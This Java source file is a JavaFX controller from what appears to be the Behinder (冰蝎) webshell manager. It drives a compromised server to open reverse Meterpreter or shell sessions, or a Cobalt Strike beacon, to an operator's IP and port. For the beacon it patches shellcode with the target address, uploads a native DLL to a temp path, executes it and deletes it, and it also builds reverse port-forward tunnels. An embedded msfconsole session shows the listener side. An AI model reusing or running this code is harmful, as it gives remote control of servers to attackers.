package com.feishu.client.ui.controller;

import java.io.ByteArrayInputStream;
import java.io.InputStream;
import java.net.Socket;
import java.net.SocketTimeoutException;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Random;
import javafx.application.Platform;
import javafx.beans.value.ChangeListener;
import javafx.beans.value.ObservableValue;
import javafx.fxml.FXML;
import javafx.scene.control.Button;
import javafx.scene.control.CheckBox;
import javafx.scene.control.Label;
import javafx.scene.control.RadioButton;
import javafx.scene.control.TextArea;
import javafx.scene.control.TextField;
import javafx.scene.control.Toggle;
import javafx.scene.control.ToggleGroup;
import javafx.scene.image.Image;
import javafx.scene.image.ImageView;
import com.feishu.client.core.AppConstants;
import com.feishu.client.core.IShellService;
import com.feishu.client.dao.ShellManager;
import com.feishu.client.utils.Utils;
import org.json.JSONArray;
import org.json.JSONObject;

/**
 * 处理反向视图界面的交互逻辑。
 */
public class ReverseViewController {
    private static final int REVERSE_SHELLCODE_PORT_HIGH_BYTE_INDEX = 275;
    private ShellManager shellManager;

    @FXML
    private TextField reverseIPText;

    @FXML
    private TextField reversePortText;

    @FXML
    private RadioButton reverseTypeMeterRadio;

    @FXML
    private RadioButton reverseTypeShellRadio;

    @FXML
    private RadioButton reverseTypeColbatRadio;

    @FXML
    private Button reverseButton;

    @FXML
    private TextArea reverseHelpTextArea;

    @FXML
    private CheckBox isolatedCheckBox;
    private IShellService currentShellService;
    private JSONObject shellEntity;
    private JSONObject effectShellEntity;
    private List<Thread> workList;
    Map<String, String> basicInfoMap;
    private Label statusLabel;
    private Map<String, Map<String, String>> payloadList;
    private List<Thread> reversePortMapThreadList = new ArrayList();
    private List<ReversePortMapWorker> reversePortMapWorkers = new ArrayList();
    private String helpContentTemplate = "root@silver:/tmp# msfconsole\r\nmsf > use exploit/multi/handler \r\nmsf exploit(multi/handler) > set payload %s\r\npayload => %s\r\nmsf exploit(multi/handler) > show options\r\n\r\nPayload options (%s):\r\n\r\n   Name   Current Setting  Required  Description\r\n   ----   ---------------  --------  -----------\r\n   LHOST                   yes       The listen address (an interface may be specified)\r\n   LPORT  4444             yes       The listen port\r\n\r\n\r\nExploit target:\r\n\r\n   Id  Name\r\n   --  ----\r\n   0   Wildcard Target\r\n\r\n\r\nmsf exploit(multi/handler) > set lhost 0.0.0.0\r\nlhost => 0.0.0.0\r\nmsf exploit(multi/handler) > exploit \r\n\r\n[*] Started reverse TCP handler on 0.0.0.0:4444 \r\n[*] Sending stage (53859 bytes) to 119.3.72.174\r\n[*] Meterpreter session 1 opened (192.168.0.166:4444 -> 119.3.72.174:47157) at 2018-08-23 11:03:41 +0800\r\n\r\nmeterpreter > ";

    /**
     * 初始化 init 相关数据或状态。
     *
     * @param shellService shellService 参数
     * @param workList workList 参数
     * @param statusLabel statusLabel 参数
     * @param basicInfoMap basicInfoMap 参数
     */
    public void init(IShellService shellService, List<Thread> workList, Label statusLabel, Map<String, String> basicInfoMap) {
        this.currentShellService = shellService;
        this.shellEntity = shellService.getShellEntity();
        this.effectShellEntity = shellService.getEffectShellEntity();
        this.workList = workList;
        this.basicInfoMap = basicInfoMap;
        this.statusLabel = statusLabel;
        initReverseView();
    }

    /**
     * 初始化 initPayloadList 相关数据或状态。
     *
     */
    private void initPayloadList() {
        Map<String, Map<String, String>> payloadList = new HashMap<>();
        Map<String, String> meterPayloadList = new HashMap<>();
        meterPayloadList.put("jsp", "java/meterpreter/reverse_tcp");
        meterPayloadList.put("php", "php/meterpreter/reverse_tcp");
        meterPayloadList.put("aspx", "windows/meterpreter/reverse_tcp");
        payloadList.put("meter", meterPayloadList);
        Map<String, String> shellPayloadList = new HashMap<>();
        shellPayloadList.put("jsp", "java/jsp_shell_reverse_tcp");
        shellPayloadList.put("php", "php/reverse_php");
        shellPayloadList.put("aspx", "windows/shell/reverse_tcp");
        payloadList.put("shell", shellPayloadList);
        payloadList.put("cs", meterPayloadList);
        this.payloadList = payloadList;
    }

    /**
     * 初始化 initReverseView 相关数据或状态。
     *
     */
    private void initReverseView() {
        initPayloadList();
        initHelpContent();
        ToggleGroup radioGroup = new ToggleGroup();
        this.reverseTypeMeterRadio.setToggleGroup(radioGroup);
        this.reverseTypeShellRadio.setToggleGroup(radioGroup);
        this.reverseTypeColbatRadio.setToggleGroup(radioGroup);
        this.reverseTypeMeterRadio.setUserData("meter");
        this.reverseTypeShellRadio.setUserData("shell");
        this.reverseTypeColbatRadio.setUserData("cs");
        radioGroup.selectedToggleProperty().addListener(new ChangeListener<Toggle>() {
            /**
             * 处理 changed 业务逻辑。
             *
             * @param observable observable 参数
             * @param oldValue oldValue 参数
             * @param newValue newValue 参数
             */
            @Override // javafx.beans.value.ChangeListener
            public void changed(ObservableValue<? extends Toggle> observable, Toggle oldValue, Toggle newValue) {
                String reverseType = newValue.getUserData().toString();
                ReverseViewController.this.updateHelpContent(reverseType);
            }
        });
        radioGroup.selectToggle(this.reverseTypeShellRadio);
        try {
            ImageView icon = new ImageView();
            icon.setImage(new Image((InputStream) new ByteArrayInputStream(Utils.getResourceData("com/feishu/client/resource/reverse.png"))));
            icon.setFitHeight(14.0d);
            icon.setPreserveRatio(true);
            this.reverseButton.setGraphic(icon);
        } catch (Exception e) {
        }
        this.reverseButton.setOnAction(event -> {
            String targetIP = this.reverseIPText.getText();
            String targetPort = this.reversePortText.getText();
            if (!Utils.checkIP(targetIP) || !Utils.checkPort(targetPort)) {
                Utils.showErrorMessage("提示", "IP或端口格式错误，请查证后再试");
                return;
            }
            if (this.reverseButton.getText().equals("关闭")) {
                this.reverseButton.setText("给我连");
                for (ReversePortMapWorker reversePortMapWorker : this.reversePortMapWorkers) {
                    try {
                        reversePortMapWorker.stop();
                    } catch (Exception e2) {
                    }
                }
                this.reversePortMapWorkers.clear();
                Runnable runner = () -> {
                    try {
                        this.currentShellService.stopReversePortMap(targetPort);
                    } catch (Exception e3) {
                    }
                };
                Thread worker = new Thread(runner);
                this.workList.add(worker);
                worker.start();
                return;
            }
            Runnable runner2 = () -> {
                boolean isPortMapTunnel = false;
                try {
                    String actualTargetIP = targetIP;
                    RadioButton currentTypeRadio = (RadioButton) radioGroup.getSelectedToggle();
                    if (currentTypeRadio == null) {
                        Platform.runLater(() -> {
                            this.statusLabel.setText("请先选择反弹类型。");
                        });
                        return;
                    }
                    if (targetIP.equals("127.0.0.1") || targetIP.equals("localhost")) {
                        startReversePortMap("127.0.0.1", targetPort);
                        isPortMapTunnel = true;
                    } else if (this.isolatedCheckBox.isSelected()) {
                        startReversePortMap(targetIP, targetPort);
                        isPortMapTunnel = true;
                        actualTargetIP = "127.0.0.1";
                    }
                    boolean finalIsPortMapTunnel1 = isPortMapTunnel;
                    Platform.runLater(() -> {
                        if (finalIsPortMapTunnel1) {
                            this.reverseButton.setText("关闭");
                        }
                    });
                    String type = currentTypeRadio.getUserData().toString();
                    JSONObject resultObj = null;
                    if (type.equals("cs")) {
                        this.basicInfoMap.get("osInfo");
                        if (!Utils.isWindows(this.basicInfoMap)) {
                            Platform.runLater(() -> {
                                Utils.showErrorMessage("提示", "cs上线暂不支持非windows平台服务端");
                            });
                            return;
                        }
                        if (this.effectShellEntity.getString("type").equals("php")) {
                            Platform.runLater(() -> {
                                Utils.showErrorMessage("提示", "cs上线暂不支持php服务端");
                            });
                            return;
                        }
                        String remoteUploadPath = "c:/windows/temp/" + Utils.getRandomString(new Random().nextInt(10)) + ".log";
                        if (this.effectShellEntity.getString("type").equals("jsp")) {
                            if (this.basicInfoMap.get("arch").toString().indexOf("64") >= 0) {
                                byte[] nativeLibraryFileContent = Utils.getResourceData("com/feishu/client/resource/native/JavaNative_x64.dll");
                                byte[] payloadFileContent = Utils.getResourceData("com/feishu/client/resource/shellcode/cs.payload.64");
                                int num = Integer.parseInt(targetPort);
                                payloadFileContent[274] = (byte) (num & 255);
                                payloadFileContent[REVERSE_SHELLCODE_PORT_HIGH_BYTE_INDEX] = (byte) ((num & AppConstants.HIGH_BYTE_MASK) >> 8);
                                byte[] payloadFileContent2 = Utils.mergeBytes(Utils.mergeBytes(payloadFileContent, actualTargetIP.getBytes()), new byte[]{0, 0, 0, 0, 0});
                                this.currentShellService.uploadFile(remoteUploadPath, nativeLibraryFileContent, true);
                                resultObj = this.currentShellService.executePayload(remoteUploadPath, Base64.getEncoder().encodeToString(payloadFileContent2));
                                this.currentShellService.deleteFile(remoteUploadPath);
                            } else {
                                byte[] nativeLibraryFileContent2 = Utils.getResourceData("com/feishu/client/resource/native/JavaNative_x32.dll");
                                byte[] payloadFileContent3 = Utils.getResourceData("com/feishu/client/resource/shellcode/cs.payload.32");
                                int num2 = Integer.parseInt(targetPort);
                                payloadFileContent3[196] = (byte) (num2 & 255);
                                payloadFileContent3[196 + 1] = (byte) ((num2 & AppConstants.HIGH_BYTE_MASK) >> 8);
                                byte[] payloadFileContent4 = Utils.mergeBytes(Utils.mergeBytes(payloadFileContent3, actualTargetIP.getBytes()), new byte[]{0, 0, 0, 0, 0});
                                this.currentShellService.uploadFile(remoteUploadPath, nativeLibraryFileContent2, true);
                                resultObj = this.currentShellService.executePayload(remoteUploadPath, Base64.getEncoder().encodeToString(payloadFileContent4));
                                this.currentShellService.deleteFile(remoteUploadPath);
                            }
                        } else if (this.effectShellEntity.getString("type").equals("aspx")) {
                            resultObj = this.currentShellService.connectBack(type, actualTargetIP, targetPort);
                            String status = resultObj.getString("status");
                            if (status.equals("fail")) {
                                String failMessage = resultObj.getString("msg");
                                Platform.runLater(() -> {
                                    this.statusLabel.setText("??????:" + failMessage);
                                });
                            } else {
                                Platform.runLater(() -> {
                                    this.statusLabel.setText("反弹成功。");
                                });
                            }
                        }
                    } else {
                        Thread.sleep(2000L);
                        resultObj = this.currentShellService.connectBack(type, actualTargetIP, targetPort);
                    }
                    String status2 = resultObj.getString("status");
                    if (status2.equals("fail")) {
                        JSONObject finalResultObj = resultObj;
                        Platform.runLater(() -> {
                            String msg = finalResultObj.getString("msg");
                            this.statusLabel.setText("反弹失败:" + msg);
                        });
                    } else {
                        Platform.runLater(() -> {
                            this.statusLabel.setText("反弹成功。");
                        });
                    }
                } catch (Exception e3) {
                    e3.printStackTrace();
                    Platform.runLater(() -> {
                        this.statusLabel.setText("操作失败:" + e3.getMessage());
                    });
                }
            };
            Thread worker2 = new Thread(runner2);
            this.workList.add(worker2);
            worker2.start();
        });
    }

    /**
     * 初始化 initHelpContent 相关数据或状态。
     *
     */
    private void initHelpContent() {
        this.reverseHelpTextArea.setText("root@silver:/tmp# msfconsole\r\nmsf > use exploit/multi/handler \r\nmsf exploit(multi/handler) > set payload %s\r\npayload => %s\r\nmsf exploit(multi/handler) > show options\r\n\r\nPayload options (%s):\r\n\r\n   Name   Current Setting  Required  Description\r\n   ----   ---------------  --------  -----------\r\n   LHOST                   yes       The listen address (an interface may be specified)\r\n   LPORT  4444             yes       The listen port\r\n\r\n\r\nExploit target:\r\n\r\n   Id  Name\r\n   --  ----\r\n   0   Wildcard Target\r\n\r\n\r\nmsf exploit(multi/handler) > set lhost 0.0.0.0\r\nlhost => 0.0.0.0\r\nmsf exploit(multi/handler) > exploit \r\n\r\n[*] Started reverse TCP handler on 0.0.0.0:4444 \r\n[*] Sending stage (53859 bytes) to 119.3.72.174\r\n[*] Meterpreter session 1 opened (192.168.0.166:4444 -> 119.3.72.174:47157) at 2018-08-23 11:03:41 +0800\r\n\r\nmeterpreter > ");
    }

    /**
     * 更新 updateHelpContent 相关数据或状态。
     *
     * @param reverseType reverseType 参数
     */
    public void updateHelpContent(String reverseType) {
        String helpContent;
        if (reverseType.equals("cs")) {
            helpContent = "冰蝎支持Java和Aspx版本的CobaltStrike一键上线功能，采用windows/beacon_https/reverse_https上线方式。\r\n因为冰蝎采用注入JVM进程方式来植入代码，如果需要退出cs会话，需先将cs会话迁移至其他进程再退出，避免JVM进程停止。";
            this.reverseHelpTextArea.setText(helpContent);
        } else {
            String shellType = this.effectShellEntity.getString("type");
            String payloadName = this.payloadList.get(reverseType).get(shellType);
            helpContent = String.format(this.helpContentTemplate, payloadName, payloadName, payloadName);
        }
        this.reverseHelpTextArea.setText(helpContent);
    }

    /**
     * 启动 startReversePortMap 相关数据或状态。
     *
     * @param listenIP listenIP 参数
     * @param listenPort listenPort 参数
     */
    private void startReversePortMap(String listenIP, String listenPort) {
        Runnable worker = () -> {
            try {
                JSONObject result = new JSONObject();
                if (this.effectShellEntity.get("type").equals("php")) {
                    result.put("status", "success");
                    Runnable backgroundRunner = () -> {
                        try {
                            this.currentShellService.createReversePortMap(listenPort);
                        } catch (Exception e) {
                        }
                    };
                    new Thread(backgroundRunner).start();
                    Thread.sleep(2000L);
                } else {
                    result = this.currentShellService.createReversePortMap(listenPort);
                }
                if (result.get("status").equals("success")) {
                    this.currentShellService.listReversePortMap();
                    Map<String, Object> paramMap = new HashMap<>();
                    paramMap.put("listenIP", listenIP);
                    paramMap.put("listenPort", listenPort);
                    ReversePortMapWorker reversePortMapWorkerDaemon = new ReversePortMapWorker("daemon", paramMap);
                    this.reversePortMapWorkers.add(reversePortMapWorkerDaemon);
                    Thread reversePortMapWorker = new Thread(reversePortMapWorkerDaemon);
                    reversePortMapWorker.start();
                    this.reversePortMapThreadList.add(reversePortMapWorker);
                    this.workList.add(reversePortMapWorker);
                    Platform.runLater(() -> {
                        this.statusLabel.setText("通信隧道创建成功。");
                    });
                } else {
                    String msg = result.getString("msg");
                    Platform.runLater(() -> {
                        this.statusLabel.setText("通信隧道创建失败：" + msg);
                    });
                }
            } catch (Exception e) {
                Platform.runLater(() -> {
                    this.statusLabel.setText("通信隧道创建失败：" + e.getMessage());
                });
            }
        };
        Thread workerThread = new Thread(worker);
        workerThread.start();
        this.workList.add(workerThread);
    }

    /**
     * 封装反向端口映射Worker相关逻辑。
     */
    class ReversePortMapWorker implements Runnable {
        private String threadType;
        private Map<String, Object> paramMap;
        private Map<String, Map<String, Object>> socketMetaList = new HashMap();

        public ReversePortMapWorker(String threadType, Map<String, Object> paramMap) {
            this.threadType = threadType;
            this.paramMap = paramMap;
        }

        /**
         * 停止 stop 相关数据或状态。
         *
         */
        public void stop() {
            for (String key : this.socketMetaList.keySet()) {
                Socket socket = (Socket) this.socketMetaList.get(key).get("socket");
                try {
                    socket.close();
                } catch (Exception e) {
                }
            }
            this.socketMetaList = null;
            for (Thread thread : ReverseViewController.this.reversePortMapThreadList) {
                thread.stop();
            }
        }

        /**
         * 运行 run 相关数据或状态。
         *
         */
        @Override // java.lang.Runnable
        public void run() {
            if (this.threadType.equals("daemon")) {
                String listenIP = this.paramMap.get("listenIP").toString();
                int listenPort = Integer.parseInt(this.paramMap.get("listenPort").toString());
                while (true) {
                    try {
                        JSONObject result = ReverseViewController.this.currentShellService.listReversePortMap();
                        JSONArray socketArr = new JSONArray(result.getString("msg"));
                        if (socketArr.length() != 0) {
                            for (int i = 0; i < socketArr.length(); i++) {
                                JSONObject socketObj = socketArr.getJSONObject(i);
                                String socketHash = socketObj.getString("socketHash");
                                if (socketHash.startsWith("reverseportmap_socket") && !this.socketMetaList.containsKey(socketHash)) {
                                    HashMap map = new HashMap();
                                    map.put("status", "ready");
                                    Socket socket = new Socket(listenIP, listenPort);
                                    map.put("status", "connected");
                                    map.put("socket", socket);
                                    map.put("socketHash", socketHash);
                                    this.socketMetaList.put(socketHash, map);
                                    Map<String, Object> paramMap = new HashMap<>();
                                    paramMap.put("listenIP", listenIP);
                                    paramMap.put("listenPort", Integer.valueOf(listenPort));
                                    paramMap.put("socketMeta", map);
                                    ReversePortMapWorker reversePortMapWorkerReader = ReverseViewController.this.new ReversePortMapWorker("read", paramMap);
                                    ReversePortMapWorker reversePortMapWorkerWriter = ReverseViewController.this.new ReversePortMapWorker("write", paramMap);
                                    ReverseViewController.this.reversePortMapWorkers.add(reversePortMapWorkerReader);
                                    ReverseViewController.this.reversePortMapWorkers.add(reversePortMapWorkerWriter);
                                    Thread reader = new Thread(reversePortMapWorkerReader);
                                    Thread writer = new Thread(reversePortMapWorkerWriter);
                                    ReverseViewController.this.reversePortMapThreadList.add(reader);
                                    ReverseViewController.this.reversePortMapThreadList.add(writer);
                                    ReverseViewController.this.workList.add(reader);
                                    ReverseViewController.this.workList.add(writer);
                                    reader.start();
                                    writer.start();
                                }
                            }
                            Thread.sleep(3000L);
                        } else {
                            return;
                        }
                    } catch (Exception e) {
                        return;
                    }
                }
            } else {
                if (this.threadType.equals("read")) {
                    Map<String, Object> socketMeta = (Map) this.paramMap.get("socketMeta");
                    String socketHash2 = socketMeta.get("socketHash").toString();
                    Socket socket2 = (Socket) socketMeta.get("socket");
                    while (true) {
                        try {
                            JSONObject responseObj = ReverseViewController.this.currentShellService.readReversePortMapData(socketHash2);
                            if (responseObj.getString("status").equals("success")) {
                                String msg = responseObj.getString("msg");
                                byte[] data = Base64.getDecoder().decode(msg);
                                socket2.getOutputStream().write(data);
                                socket2.getOutputStream().flush();
                            } else {
                                try {
                                    break;
                                } catch (Exception exception) {
                                    exception.printStackTrace();
                                }
                            }
                        } catch (Exception e2) {
                            e2.printStackTrace();
                            try {
                                ReverseViewController.this.currentShellService.stopReversePortMap(this.paramMap.get("listenPort").toString());
                                return;
                            } catch (Exception exception2) {
                                exception2.printStackTrace();
                                return;
                            }
                        }
                    }
                    try {
                        ReverseViewController.this.currentShellService.closeReversePortMap(socketHash2);
                    } catch (Exception closeException) {
                    }
                    return;
                }
                if (this.threadType.equals("write")) {
                    Map<String, Object> socketMeta2 = (Map) this.paramMap.get("socketMeta");
                    String socketHash3 = socketMeta2.get("socketHash").toString();
                    Socket socket3 = (Socket) socketMeta2.get("socket");
                    while (true) {
                        try {
                            byte[] buf = new byte[20480];
                            for (int bytesRead = socket3.getInputStream().read(buf); bytesRead > 0; bytesRead = socket3.getInputStream().read(buf)) {
                                ReverseViewController.this.currentShellService.writeReversePortMapData(Arrays.copyOfRange(buf, 0, bytesRead), socketHash3);
                            }
                            return;
                        } catch (SocketTimeoutException e3) {
                        } catch (Exception e4) {
                            try {
                                ReverseViewController.this.currentShellService.stopReversePortMap(this.paramMap.get("listenPort").toString());
                                return;
                            } catch (Exception e5) {
                                return;
                            }
                        }
                    }
                }
            }
        }

        /**
         * 关闭 close 相关数据或状态。
         *
         * @param listenIP listenIP 参数
         * @param listenPort listenPort 参数
         */
        public void close(String listenIP, String listenPort) {
        }
    }
}
